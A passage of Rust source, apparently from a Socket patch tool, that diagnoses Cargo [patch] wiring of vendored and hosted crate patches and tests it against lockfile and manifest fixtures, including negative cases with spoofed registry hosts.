        .filter(|w| w.vref.uuid == vref.uuid && w.vref.leaf == vref.leaf)
        .map(|w| (w.table.as_str(), vref.uuid.clone()))
        .collect();
    let others = distinct(
        bypass
            .lock
            .packages()
            .iter()
            .filter(|p| p.name == name && cargo_tag::strip_tag(&p.version) != version)
            .map(|p| cargo_tag::strip_tag(&p.version).to_string()),
    );
    let mut declared: Vec<&Decl> = Vec::new();
    let mut pinned_elsewhere: Vec<(&Decl, String)> = Vec::new();
    for d in bypass.decls.and_then(|d| d.get(name)).into_iter().flatten() {
        match route(d, &pins, version, &others) {
            Route::Unpinned(_) if d.source != DeclSource::Path => declared.push(d),
            Route::Pin(uuid) if uuid != vref.uuid => pinned_elsewhere.push((d, uuid)),
            _ => {}
        }
    }
    // A declaration pinned to ANOTHER Socket patch builds that patch's copy,
    // not this one. Only a ref for that patch at this very package, emitted by
    // the hosted pass (from the lock, or a conflict pair beside a lock pin)
    // and not itself withheld, puts the pair before the CLI's conflict gate;
    // otherwise (a stale lock, a lock line whose config index disagrees,
    // another locked version) nothing else says so. "Withheld" here is exactly
    // the CLI's `bypassed_ref`: a file-scoped mark on the ref's own file; any
    // other mark leaves the ref in the conflict gate. Refs and marks carry
    // the canonical purl (cargo names folded), `purl` the lock's spelling.
    let key = canonical_base_purl(purl);
    let gated = |uuid: &str| {
        out.refs.iter().any(|r| {
            r.uuid == uuid
                && r.purl == key
                && !out.unattested.iter().any(|u| {
                    u.kind.file_scoped()
                        && u.uuid == uuid
                        && u.purl == key
                        && u.file == r.source_file
                })
        })
    };
    let other_patch: Vec<(&Decl, String)> = pinned_elsewhere
        .into_iter()
        .filter(|(_, uuid)| !gated(uuid))
        .collect();
    let other_declared = other_patch
        .iter()
        .map(|(d, uuid)| format!("{} (Socket patch {uuid})", d.describe(name)))
        .collect::<Vec<_>>()
        .join(", and ");
    // Named in every detail, so one `vex` run shows each cause.
    let also_other = if other_patch.is_empty() {
        String::new()
    } else {
        format!(". Also: {other_declared}, which no wiring of that patch pairs with this copy")
    };
    let locked = same_version_foreign_entry(ctx, bypass.lock, name, version);
    let redirects = format!(
        "which no [patch] entry pointing at {} redirects",
        vref.artifact_rel
    );
    let (file, detail) = match (declared.first(), locked) {
        (Some(first), _) => {
            let evidence = locked.map_or_else(String::new, |source| {
                format!("; {CARGO_LOCK} also locks {name} {version} from {source}")
            });
            let declared = describe_all(declared.iter().copied(), name);
            (
                first.file.as_str(),
                format!(
                    "{declared}, {redirects}: cargo resolves that declaration as a separate \
                     package, so the crate declaring it builds an unpatched {name} that the \
                     requirement allows to be {version}{evidence}. Re-running `vendor` does \
                     not change this: declare {name} from crates.io there (or point a \
                     [patch] table for its source at the copy), or roll the patch \
                     back{also_other}"
                ),
            )
        }
        (None, Some(source)) => {
            // An entry a `[patch]` table pointing at the copy redirects
            // (crates.io under `[patch.crates-io]`, another registry or a
            // git repository under its own table, a registry's by its index
            // URL or by the name the config defines for it) is stale: cargo
            // would redirect it. Any other is declared by some dependency,
            // or left over from one that was removed.
            let stale = DeclSource::of_lock_source(source).and_then(|src| {
                pins.iter()
                    .find(|(table, _)| {
                        let index = bypass.registries.get(table.trim());
                        src.patched_by(None, table)
                            || index.is_some_and(|index| src.patched_by(None, index))
                    })
                    .map(|(table, _)| *table)
            });
            // The bare `name@version` is ambiguous beside the copy.
            let spec = lock_entry_spec(source, name, version);
            let remedy = if let Some(table) = stale {
                // `vendor` writes `[patch.crates-io]` only, so it re-locks
                // only a crates.io entry.
                let vendor = if is_crates_io_patch_table(table) {
                    "re-run `socket-patch vendor`, or "
                } else {
                    ""
                };
                let table = if table.contains("://") {
                    format!("\"{table}\"")
                } else {
                    table.to_string()
                };
                format!(
                    "the entry is stale (`[patch.{table}]` redirects its source), so \
                     re-lock: {vendor}`cargo update -p {spec}`"
                )
            } else {
                format!(
                    "`cargo tree -i {spec}` names the dependency that declares it \
                     (change that declaration or roll the patch back); if none does any \
                     more, re-lock with `cargo update -p {spec}`"
                )
            };
            (
                CARGO_LOCK,
                format!(
                    "{CARGO_LOCK} also locks {name} {version} from {source}, {redirects}: \
                     cargo builds that copy unpatched beside the vendored one; \
                     {remedy}{also_other}"
                ),
            )
        }
        (None, None) => {
            let Some((first, _)) = other_patch.first() else {
                return;
            };
            (
                first.file.as_str(),
                format!(
                    "{other_declared}, which no wiring of that patch for {name} {version} pairs \
                     with this copy (a stale {CARGO_LOCK}, or a registry definition that \
                     disagrees): cargo resolves that declaration from that patch's registry, \
                     so the crate declaring it builds {name} with another patch than the copy \
                     at {}, and the requirement allows it to be {version}. Keep one patch for \
                     {name}: pin that declaration to this patch (or drop it), or roll this \
                     patch back",
                    vref.artifact_rel
                ),
            )
        }
    };
    out.unattested(
        purl,
        &vref.uuid,
        file,
        detail,
        UnattestedKind::CargoPatchBypassed,
    );
}

/// Vendored refs from one file's `[patch]` tables. `shadow` (the root
/// manifest's) names why cargo ignores an entry (a higher-precedence item
/// replaces it), if so.
async fn vendored_from_patches(
    ctx: &DiscoverCtx<'_>,
    file: &str,
    doc: &DocumentMut,
    shadow: Option<&Shadow>,
    bypass: &Bypass<'_>,
    out: &mut Discovery,
) {
    let lock = bypass.lock;
    for entry in patch_entries(doc) {
        let Some(path) = entry.path else {
            continue; // a git / registry patch
        };
        if !names_vendor_dir(path) {
            continue; // a user path, or the uuid-less `.socket/cargo-patches/`
        }
        let name = entry.name;
        if let Some(why) = shadow.and_then(|s| s.why(entry.source, entry.key, entry.path, None)) {
            out.diag(
                DIAG_REF_INVALID,
                file,
                format!(
                    "{file}: [patch] entry `{}` for {name} points at {path:?}, but {why}; \
                     not counted",
                    entry.key
                ),
            );
            continue;
        }
        let Some(vref) = vendor_ref(path).filter(|v| v.eco == "cargo") else {
            out.diag(
                DIAG_REF_INVALID,
                file,
                format!(
                    "{file}: [patch] path {path:?} for {name} is not this project's \
                     .socket/vendor/cargo/<uuid>/<name>-<version> copy"
                ),
            );
            continue;
        };
        // One `<name>-<version>` directory, named for THIS entry's crate.
        let version =
            cargo_copy_leaf(&vref.leaf).and_then(|leaf| leaf.strip_prefix(&format!("{name}-")));
        let Some((version, purl)) =
            version.and_then(|v| simple_purl("cargo", name, v).map(|purl| (v, purl)))
        else {
            out.diag(
                DIAG_REF_INVALID,
                file,
                format!(
                    "{file}: [patch] path {path:?} does not name a {name}-<version> copy \
                     for {name}"
                ),
            );
            continue;
        };
        let tag = copy_tag(ctx, &vref.artifact_rel, out).await;
        if let CopyTag::Tagged(t) = &tag {
            if *t != vref.uuid {
                // Cargo builds this copy as `<version>+socket.<t>`: not the
                // patch its path names.
                out.diag(
                    DIAG_REF_INVALID,
                    file,
                    format!(
                        "{file}: [patch] entry for {name} points at {}, but that copy's \
                         {CARGO_TOML} is tagged for patch {t}; not counted",
                        vref.artifact_rel
                    ),
                );
                continue;
            }
        }
        let copy_tagged = matches!(tag, CopyTag::Tagged(_) | CopyTag::Unreadable);
        if let Lock::Parsed(lock) = lock {
            let claim = lock.vendored_in_use(name, version, &vref.uuid, copy_tagged);
            let relock_pending =
                matches!(claim, CopyClaim::OtherTag(_) | CopyClaim::UntaggedOverride);
            let why = match claim {
                CopyClaim::Consumed => None,
                CopyClaim::OtherTag(other) => Some(format!(
                    "{CARGO_LOCK} builds the copy tagged for patch {other} ({name} {})",
                    cargo_tag::tag_version(version, other)
                )),
                CopyClaim::UntaggedOverride => Some(format!(
                    "{CARGO_LOCK} builds an untagged {name} {version}, not the copy (which \
                     cargo would lock as {}): another [patch] or path dependency overrides it",
                    cargo_tag::tag_version(version, &vref.uuid)
                )),
                CopyClaim::NotConsumed => Some(format!(
                    "{CARGO_LOCK} does not build {name}@{version} from it (an unused patch, \
                     or the lock resolves it from a registry)"
                )),
            };
            if let Some(why) = why {
                // The manifest still routes the crate to this copy and the
                // lock entry is detached: only the lock's generation lags,
                // and the next unlocked build consumes the copy.
                if relock_pending {
                    out.withheld.push(super::Recognized {
                        uuid: vref.uuid.clone(),
                        mode: super::WiringMode::Vendored,
                        file: std::path::PathBuf::from(file),
                    });
                }
                out.diag(
                    DIAG_REF_INVALID,
                    file,
                    format!(
                        "{file}: [patch] entry for {name} points at {}, but {why}; not counted",
                        vref.artifact_rel
                    ),
                );
                continue;
            }
        }
        patch_bypassed(ctx, bypass, &vref, name, version, &purl, out);
        out.push(PatchedRef::vendored(purl, &vref, file, None));
    }
}

#[cfg(test)]
mod tests {
    use super::super::testing::*;
    use super::super::*;

    async fn run(p: &Project) -> Discovery {
        p.run(|c, o| Box::pin(super::extract(c, o))).await
    }

    /// The uuid (and uuid-shaped grant token) the committed redirect
    /// fixtures use.
    const FIXTURE_UUID: &str = "55555555-5555-5555-5555-555555555555";
    const FIXTURE_OLD_UUID: &str = "00000000-0000-0000-0000-000000000000";
    const CKSUM: &str = "deadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef";
    const CRATES_IO: &str = "registry+https://github.com/rust-lang/crates.io-index";

    fn index(uuid: &str) -> String {
        format!("sparse+https://patch.socket.dev/patch-registry/cargo/{TOKEN}/{uuid}/index/")
    }

    fn lock(pkgs: &[(&str, &str, Option<&str>, Option<&str>)]) -> String {
        let mut s = String::from(
            "# This file is automatically @generated by Cargo.\n\
             # It is not intended for manual editing.\nversion = 4\n\n\
             [[package]]\nname = \"app\"\nversion = \"0.1.0\"\n",
        );
        for (name, version, source, checksum) in pkgs {
            s.push_str(&format!(
                "\n[[package]]\nname = \"{name}\"\nversion = \"{version}\"\n"
            ));
            if let Some(src) = source {
                s.push_str(&format!("source = \"{src}\"\n"));
            }
            if let Some(c) = checksum {
                s.push_str(&format!("checksum = \"{c}\"\n"));
            }
        }
        s
    }

    fn manifest(deps: &str) -> String {
        format!("[package]\nname = \"app\"\nversion = \"0.1.0\"\n\n[dependencies]\n{deps}\n")
    }

    /// A workspace root over `crates/*` that is also a package declaring
    /// `deps`.
    fn workspace_root(deps: &str) -> String {
        format!(
            "[workspace]\nmembers = [\"crates/*\"]\n\n{}",
            manifest(deps)
        )
    }

    fn pinned(name: &str, version: &str, uuid: &str) -> String {
        format!("{name} = {{ version = \"{version}\", registry = \"socket-patch-{uuid}\" }}")
    }

    fn registry_block(uuid: &str) -> String {
        format!(
            "[registries.socket-patch-{uuid}]\nindex = \"{}\"\n",
            index(uuid)
        )
    }

    fn vendor_path(uuid: &str, leaf: &str) -> String {
        format!(".socket/vendor/cargo/{uuid}/{leaf}")
    }

    fn patch_config(entries: &[(&str, &str)]) -> String {
        let mut s = String::from("[patch.crates-io]\n");
        for (name, path) in entries {
            s.push_str(&format!("{name} = {{ path = \"{path}\" }}\n"));
        }
        s
    }

    fn hosted(purl: &str, uuid: &str) -> (String, String, WiringMode) {
        (purl.to_string(), uuid.to_string(), WiringMode::Hosted)
    }

    // ── hosted: committed rewriter goldens ───────────────────────────

    #[tokio::test]
    async fn golden_hosted_fixtures_yield_the_patch_uuid_not_the_token() {
        for case in [
            "basic",
            "two-sections",
            "table-form",
            "renamed",
            "supersede",
        ] {
            let p = Project::new();
            p.copy_fixture(&format!("redirect/cargo/cargo/{case}/expected"));
            let out = run(&p).await;
            assert_refs(
                &out,
                &[("pkg:cargo/serde@1.0.190", FIXTURE_UUID, WiringMode::Hosted)],
            );
            assert!(out.diagnostics.is_empty(), "{case}: {:#?}", out.diagnostics);
            let r = &out.refs[0];
            assert_eq!(
                r.source_file,
                std::path::PathBuf::from("Cargo.lock"),
                "{case}"
            );
            assert_eq!(
                r.locked_integrity,
                Some(LockIntegrity::Sha256Hex(CKSUM.into())),
                "{case}"
            );
            assert!(r.integrity_required && r.lockfile_basis_ok(), "{case}");
            assert!(r
                .url
                .as_deref()
                .is_some_and(|u| u.starts_with("sparse+https://")));
        }
    }

    /// The `rerun` / `commented-config` goldens have no `expected/` tree
    /// (nothing changes); their `input/` is already the redirected shape.
    #[tokio::test]
    async fn golden_rerun_input_is_already_a_ref() {
        for case in ["rerun", "commented-config"] {
            let p = Project::new();
            p.copy_fixture(&format!("redirect/cargo/cargo/{case}/input"));
            let out = run(&p).await;
            assert_refs(
                &out,
                &[("pkg:cargo/serde@1.0.190", FIXTURE_UUID, WiringMode::Hosted)],
            );
        }
    }

    /// The pre-rewrite inputs are ordinary crates.io projects: nothing.
    #[tokio::test]
    async fn golden_inputs_are_registry_only() {
        for case in ["basic", "two-sections", "table-form", "renamed"] {
            let p = Project::new();
            p.copy_fixture(&format!("redirect/cargo/cargo/{case}/input"));
            let out = run(&p).await;
            assert_refs(&out, &[]);
            assert!(out.diagnostics.is_empty(), "{case}: {:#?}", out.diagnostics);
        }
    }

    /// The supersede golden's INPUT: pinned (manifest + lock + config) to
    /// the older patch — that older uuid is the ref.
    #[tokio::test]
    async fn golden_supersede_input_yields_the_old_patch() {
        let p = Project::new();
        p.copy_fixture("redirect/cargo/cargo/supersede/input");
        let out = run(&p).await;
        assert_refs(
            &out,
            &[(
                "pkg:cargo/serde@1.0.190",
                FIXTURE_OLD_UUID,
                WiringMode::Hosted,
            )],
        );
    }

    // ── hosted: shapes ───────────────────────────────────────────────

    /// #679: a dependency added after the hosted pin resolves its own
    /// crates.io copy of the same cfg-if 1.0.4 (cargo cannot unify the two
    /// sources), so the build compiles the unpatched copy too. The ref is
    /// withheld from attestation, diagnosed, and kept as `shadowed` so
    /// rollback / remove still unwind the pin.
    #[tokio::test]
    async fn crates_io_twin_of_the_hosted_crate_withholds_the_ref() {
        for other in [
            CRATES_IO.to_string(),
            "git+https://github.com/rust-lang/cfg-if?rev=1#abc".to_string(),
        ] {
            let p = Project::new();
            p.write("Cargo.toml", manifest(&pinned("cfg-if", "1.0.4", UUID_A)));
            p.write(
                "Cargo.lock",
                lock(&[
                    ("cfg-if", "1.0.4", Some(&other), Some(CKSUM)),
                    ("cfg-if", "1.0.4", Some(&index(UUID_A)), Some(CKSUM)),
                    ("crc32fast", "1.5.0", Some(CRATES_IO), Some(CKSUM)),
                ]),
            );
            p.write(".cargo/config.toml", registry_block(UUID_A));
            let out = run(&p).await;
            assert_refs(&out, &[]);
            assert_eq!(
                out.shadowed
                    .iter()
                    .map(|r| (r.purl.as_str(), r.uuid.as_str()))
                    .collect::<Vec<_>>(),
                [("pkg:cargo/cfg-if@1.0.4", UUID_A)],
                "{other}"
            );
            assert!(
                out.diagnostics
                    .iter()
                    .any(|d| d.code == DIAG_REF_UNATTRIBUTABLE
                        && d.detail.contains("cfg-if")
                        && d.detail.contains("UNPATCHED")),
                "{other}: {:#?}",
                out.diagnostics
            );
        }
        // Another VERSION from crates.io is a different package: no effect.
        let p = Project::new();
        p.write("Cargo.toml", manifest(&pinned("cfg-if", "1.0.4", UUID_A)));
        p.write(
            "Cargo.lock",
            lock(&[
                ("cfg-if", "0.1.10", Some(CRATES_IO), Some(CKSUM)),
                ("cfg-if", "1.0.4", Some(&index(UUID_A)), Some(CKSUM)),
            ]),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/cfg-if@1.0.4", UUID_A, WiringMode::Hosted)],
        );
        assert!(out.shadowed.is_empty());
    }

    #[tokio::test]
    async fn workspace_and_target_tables_carry_the_pin() {
        let p = Project::new();
        p.write(
            "Cargo.toml",
            format!(
                "[workspace]\nmembers = [\"m\"]\n\n[workspace.dependencies]\n{}\n\n\
                 [target.'cfg(unix)'.dependencies]\n{}\n\n[dependencies]\n\
                 serde.workspace = true\nlibc = {{ workspace = true }}\n",
                pinned("serde", "1", UUID_A),
                pinned("libc", "0.2", UUID_B),
            ),
        );
        p.write(
            "Cargo.lock",
            lock(&[
                ("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM)),
                ("libc", "0.2.9", Some(&index(UUID_B)), Some(CKSUM)),
            ]),
        );
        let out = run(&p).await;
        assert_refs(
            &out,
            &[
                ("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted),
                ("pkg:cargo/libc@0.2.9", UUID_B, WiringMode::Hosted),
            ],
        );
        assert!(out.diagnostics.is_empty(), "{:#?}", out.diagnostics);
    }

    /// A lock whose `bar` (crates.io) pulls in `foo`, locked from Socket
    /// patch A, under a root manifest holding `manifest_tail` after its
    /// `bar = "1"` dependency.
    fn transitive_foo(manifest_tail: &str) -> Project {
        let p = Project::new();
        p.write(
            "Cargo.toml",
            format!("{}{manifest_tail}", manifest("bar = \"1\"")),
        );
        p.write(
            "Cargo.lock",
            lock(&[
                ("bar", "1.0.0", Some(CRATES_IO), Some(CKSUM)),
                ("foo", "1.0.0", Some(&index(UUID_A)), Some(CKSUM)),
            ]),
        );
        p.write(".cargo/config.toml", registry_block(UUID_A));
        p
    }

    /// Asserts the Socket-sourced `foo` of [`transitive_foo`] is no ref, is
    /// diagnosed against the lock, and leaves a ledger record for it dead,
    /// while the lock entry stays a pin `rollback` / `remove` unwind.
    fn assert_foo_unrouted(out: &Discovery, what: &str) {
        assert_refs(out, &[]);
        assert!(
            out.diagnostics
                .iter()
                .any(|d| d.code == DIAG_REF_UNATTRIBUTABLE
                    && d.file == std::path::Path::new("Cargo.lock")
                    && d.detail.contains("pkg:cargo/foo@1.0.0")
                    && d.detail.contains("not attested")),
            "{what}: {:#?}",
            out.diagnostics
        );
        assert_eq!(
            out.hosted_claim("pkg:cargo/foo@1.0.0", UUID_A),
            Some(false),
            "{what}"
        );
        assert_eq!(
            out.shadowed
                .iter()
                .map(|r| (r.purl.as_str(), r.uuid.as_str(), r.mode))
                .collect::<Vec<_>>(),
            [("pkg:cargo/foo@1.0.0", UUID_A, WiringMode::Hosted)],
            "{what}"
        );
    }

    /// A Socket-sourced lock entry that no declaration cargo honors routes
    /// to the patch is a stale entry: cargo resolves a dependency from the
    /// source its declaration names, so it takes the crate from crates.io
    /// and rewrites the lock (or fails under `--locked`). Real cargo 1.93
    /// builds the upstream crate in each of these.
    #[tokio::test]
    async fn a_lock_entry_no_declaration_routes_is_not_a_ref() {
        let reg = format!("registry = \"socket-patch-{UUID_A}\"");
        // Only a crates.io dependent declares the crate.
        let out = run(&transitive_foo("")).await;
        assert_foo_unrouted(&out, "transitive, nothing names the patch");

        // #2045: the only declaration naming the patch is a `[patch.crates-io]`
        // entry cargo ignores, because a crates.io URL table replaces it.
        let dead_patch = format!(
            "\n[patch.crates-io]\nfoo = {{ version = \"1.0.0\", {reg} }}\n\n\
             [patch.\"https://github.com/rust-lang/crates.io-index\"]\n\
             other = {{ path = \"other\" }}\n"
        );
        let out = run(&transitive_foo(&dead_patch)).await;
        assert_foo_unrouted(&out, "a [patch] entry cargo ignores");
        assert!(
            out.diagnostics
                .iter()
                .any(|d| d.detail.contains("pins nothing there")),
            "{:#?}",
            out.diagnostics
        );

        // A `[workspace.dependencies]` template nothing inherits.
        let dead_template = format!(
            "\n[workspace]\n\n[workspace.dependencies]\nfoo = {{ version = \"1.0.0\", {reg} }}\n"
        );
        let out = run(&transitive_foo(&dead_template)).await;
        assert_foo_unrouted(&out, "a template nothing inherits");

        // A pinned declaration whose requirement excludes the locked version
        // is about another version.
        let other_version =
            format!("\n[dev-dependencies]\nfoo = {{ version = \"=1.0.5\", {reg} }}\n");
        let out = run(&transitive_foo(&other_version)).await;
        assert_foo_unrouted(&out, "a pin for another version");

        // No root manifest, or one cargo cannot parse: nothing routes
        // anything, and cargo builds nothing from the lock alone.
        for root_manifest in [None, Some("[dependencies\nfoo = ")] {
            let p = Project::new();
            if let Some(text) = root_manifest {
                p.write("Cargo.toml", text);
            }
            p.write(
                "Cargo.lock",
                lock(&[("foo", "1.0.0", Some(&index(UUID_A)), Some(CKSUM))]),
            );
            let out = run(&p).await;
            assert_foo_unrouted(&out, "no usable root manifest");
        }
    }

    /// A `[patch]` registry pin cargo honors routes a crate that only
    /// registry dependents declare: real cargo 1.93 builds the patched crate
    /// under `--locked` from a root-manifest entry and from a project-config
    /// one alike.
    #[tokio::test]
    async fn a_live_patch_pin_routes_a_transitive_crate() {
        let pin = format!(
            "[patch.crates-io]\nfoo = {{ version = \"1.0.0\", registry = \"socket-patch-{UUID_A}\" }}\n"
        );
        let p = transitive_foo(&format!("\n{pin}"));
        let out = run(&p).await;
        assert_refs(&out, &[("pkg:cargo/foo@1.0.0", UUID_A, WiringMode::Hosted)]);
        assert!(out.diagnostics.is_empty(), "{:#?}", out.diagnostics);
        assert!(out.unattested.is_empty(), "{:#?}", out.unattested);

        let p = transitive_foo("");
        p.write(
            ".cargo/config.toml",
            format!("{}\n{pin}", registry_block(UUID_A)),
        );
        let out = run(&p).await;
        assert_refs(&out, &[("pkg:cargo/foo@1.0.0", UUID_A, WiringMode::Hosted)]);
        assert!(out.diagnostics.is_empty(), "{:#?}", out.diagnostics);
        assert!(out.unattested.is_empty(), "{:#?}", out.unattested);
    }

    // ── a workspace member is not the root ───────────────────────────

    /// The package `app/` of a checkout whose top-level `Cargo.toml` is
    /// `workspace_manifest`, wired both ways inside `app/`: a hosted pin
    /// (manifest, member-local lock and config) for serde and a vendored
    /// `[patch]` copy of cfg-if.
    fn wired_package_under(workspace_manifest: &str, package_keys: &str) -> Project {
        let rel = vendor_path(UUID_B, "cfg-if-1.0.4");
        let tagged = crate::vendor::cargo_tag::tag_version("1.0.4", UUID_B);
        let p = Project::nested("app");
        p.write("../Cargo.toml", workspace_manifest);
        p.write(
            "Cargo.toml",
            format!(
                "[package]\nname = \"app\"\nversion = \"0.1.0\"\n{package_keys}\n\
                 [dependencies]\n{}\ncfg-if = \"1\"\n\n\
                 [patch.crates-io]\ncfg-if = {{ path = \"{rel}\" }}\n",
                pinned("serde", "1", UUID_A)
            ),
        );
        p.write(
            &format!("{rel}/Cargo.toml"),
            format!("[package]\nname = \"cfg-if\"\nversion = \"{tagged}\"\n"),
        );
        p.write(
            "Cargo.lock",
            lock(&[
                ("serde", "1.0.1", Some(&index(UUID_A)), Some(CKSUM)),
                ("cfg-if", &tagged, None, None),
            ]),
        );
        p.write(".cargo/config.toml", registry_block(UUID_A));
        p
    }

    /// Cargo reads `[patch]` and `Cargo.lock` at the workspace root only: a
    /// member's `[patch]` is ignored and a lock beside it is never read
    /// (real cargo 1.93 builds the workspace lock's crates.io crate from
    /// inside the member, `--locked`). Nothing in a member is wiring; its
    /// identities stay recognized, so a ledger record is dead, and each file
    /// carrying one says where to run. The member's hosted pin stays one
    /// `rollback` / `remove` unwind.
    #[tokio::test]
    async fn a_workspace_member_is_not_read_as_the_root() {
        let both = [
            ("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted),
            ("pkg:cargo/cfg-if@1.0.4", UUID_B, WiringMode::Vendored),
        ];
        for (workspace, package_keys, what) in [
            ("[workspace]\nmembers = [\"app\"]\n", "", "a listed member"),
            (
                "[workspace]\nmembers = [\"crates/*\"]\n",
                "workspace = \"..\"\n",
                "package.workspace",
            ),
        ] {
            let p = wired_package_under(workspace, package_keys);
            let out = run(&p).await;
            assert_refs(&out, &[]);
            assert!(out.unattested.is_empty(), "{what}: {:#?}", out.unattested);
            assert_eq!(
                out.shadowed
                    .iter()
                    .map(|r| (r.purl.as_str(), r.uuid.as_str(), r.mode))
                    .collect::<Vec<_>>(),
                [("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
                "{what}"
            );
            for file in ["Cargo.toml", "Cargo.lock"] {
                assert!(
                    out.diagnostics
                        .iter()
                        .any(|d| d.code == DIAG_REF_UNATTRIBUTABLE
                            && d.file == std::path::Path::new(file)
                            && d.detail.contains("workspace")),
                    "{what}: {file}: {:#?}",
                    out.diagnostics
                );
            }
            assert_eq!(
                out.hosted_claim("pkg:cargo/serde@1.0.1", UUID_A),
                Some(false),
                "{what}"
            );
            assert_eq!(
                out.vendored_claim(
                    "pkg:cargo/cfg-if@1.0.4",
                    UUID_B,
                    &vendor_path(UUID_B, "cfg-if-1.0.4")
                ),
                Some(false),
                "{what}"
            );
        }

        // The same package outside any workspace, under one that excludes
        // it, or a workspace root itself: its own files are what cargo reads.
        for (workspace, package_keys, what) in [
            (
                "[package]\nname = \"other\"\nversion = \"0.1.0\"\n",
                "",
                "no workspace above",
            ),
            (
                "[workspace]\nmembers = [\"crates/*\"]\nexclude = [\"app\"]\n",
                "",
                "excluded",
            ),
            (
                "[workspace]\nmembers = [\"app\"]\n",
                "\n[workspace]\n",
                "its own root",
            ),
        ] {
            let p = wired_package_under(workspace, package_keys);
            let out = run(&p).await;
            assert_refs(&out, &both);
            assert!(out.diagnostics.is_empty(), "{what}: {:#?}", out.diagnostics);
        }
    }

    /// `--patch-server-url` origins count; without them the same lock is
    /// not a ref, and the manifest pin is diagnosed as unresolved.
    #[tokio::test]
    async fn configured_origin_is_accepted_and_otherwise_diagnosed() {
        let src =
            format!("sparse+http://127.0.0.1:4545/patch-registry/cargo/{TOKEN}/{UUID_A}/index/");
        let write = |p: &Project| {
            p.write("Cargo.toml", manifest(&pinned("serde", "1", UUID_A)));
            p.write(
                "Cargo.lock",
                lock(&[("serde", "1.0.1", Some(&src), Some(CKSUM))]),
            );
            p.write(
                ".cargo/config.toml",
                format!("[registries.socket-patch-{UUID_A}]\nindex = \"{src}\"\n"),
            );
        };
        let p = Project::new().with_origin("http://127.0.0.1:4545");
        write(&p);
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
        );
        assert!(out.diagnostics.is_empty(), "{:#?}", out.diagnostics);

        let p = Project::new();
        write(&p);
        let out = run(&p).await;
        assert_refs(&out, &[]);
        assert_eq!(diag_codes(&out), vec![DIAG_REF_UNATTRIBUTABLE]);
        // The boundary of rule 11: a patch server OUTSIDE the allowlist and
        // a host-independent `socket-patch-<uuid>` name recognize nothing,
        // so a ledger record for it is left to the ledger's own evidence
        // (staging / test servers without `--patch-server-url`).
        assert_eq!(out.hosted_claim("pkg:cargo/serde@1.0.1", UUID_A), None);
    }

    /// A pin-less (hand-edited) Socket-sourced entry is still a wiring ref,
    /// but it cannot use the not-installed lockfile basis.
    #[tokio::test]
    async fn missing_or_malformed_checksum_blocks_the_lockfile_basis() {
        for checksum in [None, Some("DEADBEEF"), Some("")] {
            let p = Project::new();
            p.write("Cargo.toml", manifest(&pinned("serde", "1", UUID_A)));
            p.write(
                "Cargo.lock",
                lock(&[("serde", "1.0.1", Some(&index(UUID_A)), checksum)]),
            );
            let out = run(&p).await;
            assert_refs(
                &out,
                &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
            );
            assert_eq!(out.refs[0].locked_integrity, None);
            assert!(!out.refs[0].lockfile_basis_ok(), "{checksum:?}");
        }
    }

    /// A v1 lock (cargo < 1.41) keeps the pin in `[metadata]`, keyed by
    /// the source — the shape the hosted rewriter writes for a v1 lock. It
    /// is the lockfile basis exactly like v2+'s inline checksum; a
    /// `[metadata]` checksum filed under ANOTHER source (the crates.io
    /// original) pins nothing. REGRESSION: the `[metadata]` table was not
    /// read, so a not-installed v1 hosted checkout could never attest.
    #[tokio::test]
    async fn v1_metadata_checksum_is_the_lockfile_pin() {
        let v1 = |key_source: &str| {
            let src = index(UUID_A);
            format!(
                "[[package]]\nname = \"app\"\nversion = \"0.1.0\"\ndependencies = [\n \
                 \"serde 1.0.1 ({src})\",\n]\n\n[[package]]\nname = \"serde\"\n\
                 version = \"1.0.1\"\nsource = \"{src}\"\n\n[metadata]\n\
                 \"checksum serde 1.0.1 ({key_source})\" = \"{CKSUM}\"\n"
            )
        };
        let p = Project::new();
        p.write("Cargo.toml", manifest(&pinned("serde", "1", UUID_A)));
        p.write("Cargo.lock", v1(&index(UUID_A)));
        let out = run(&p).await;
        assert_refs(
            &out,
            &[("pkg:cargo/serde@1.0.1", UUID_A, WiringMode::Hosted)],
        );
        assert_eq!(
            out.refs[0].locked_integrity,
            Some(LockIntegrity::Sha256Hex(CKSUM.to_string()))
        );
        assert!(out.refs[0].lockfile_basis_ok());
        assert!(out.diagnostics.is_empty(), "{:?}", out.diagnostics);

        let p = Project::new();
        p.write("Cargo.toml", manifest(&pinned("serde", "1", UUID_A)));
        p.write("Cargo.lock", v1(CRATES_IO));
        let out = run(&p).await;
        assert_eq!(out.refs.len(), 1, "{:?}", out.refs);
        assert_eq!(out.refs[0].locked_integrity, None);
        assert!(!out.refs[0].lockfile_basis_ok());
    }

    // ── hosted: negatives ────────────────────────────────────────────

    #[tokio::test]
    async fn non_socket_hosts_and_non_registry_sources_are_not_refs() {
        let p = Project::new();
        p.write(
            "Cargo.lock",
            lock(&[
                // A uuid-shaped path segment on someone else's registry.
                (
                    "a",
                    "1.0.0",
                    Some(&format!("sparse+https://evil.example/cargo/{UUID_A}/index/")),
                    Some(CKSUM),
                ),
                // Look-alike host.
                (
                    "b",
                    "1.0.0",
                    Some(&format!("sparse+https://patch.socket.dev.evil.example/{UUID_A}/index/")),
                    Some(CKSUM),
                ),
                // Plain http to the real host.
                (
                    "c",
                    "1.0.0",
                    Some(&format!("sparse+http://patch.socket.dev/patch-registry/cargo/{TOKEN}/{UUID_A}/index/")),
                    Some(CKSUM),
                ),
                // Userinfo.
                (
                    "d",
                    "1.0.0",
                    Some(&format!("sparse+https://u:p@patch.socket.dev/patch-registry/cargo/{TOKEN}/{UUID_A}/index/")),
                    Some(CKSUM),
                ),
                // A git source on the patch host is not something we write.
                (
                    "e",
                    "1.0.0",
                    Some(&format!("git+https://patch.socket.dev/x/{UUID_A}#abc")),
                    None,
                ),
                // Placeholder / non-canonical uuid.
                (
                    "f",
                    "1.0.0",
                    Some("sparse+https://patch.socket.dev/patch-registry/cargo/TOKEN/UUID/index/"),
                    Some(CKSUM),
                ),
                ("g", "1.0.0", Some(CRATES_IO), Some(CKSUM)),
                ("h", "1.0.0", Some("sparse+https://index.crates.io/"), Some(CKSUM)),
                // Workspace member / path dep.
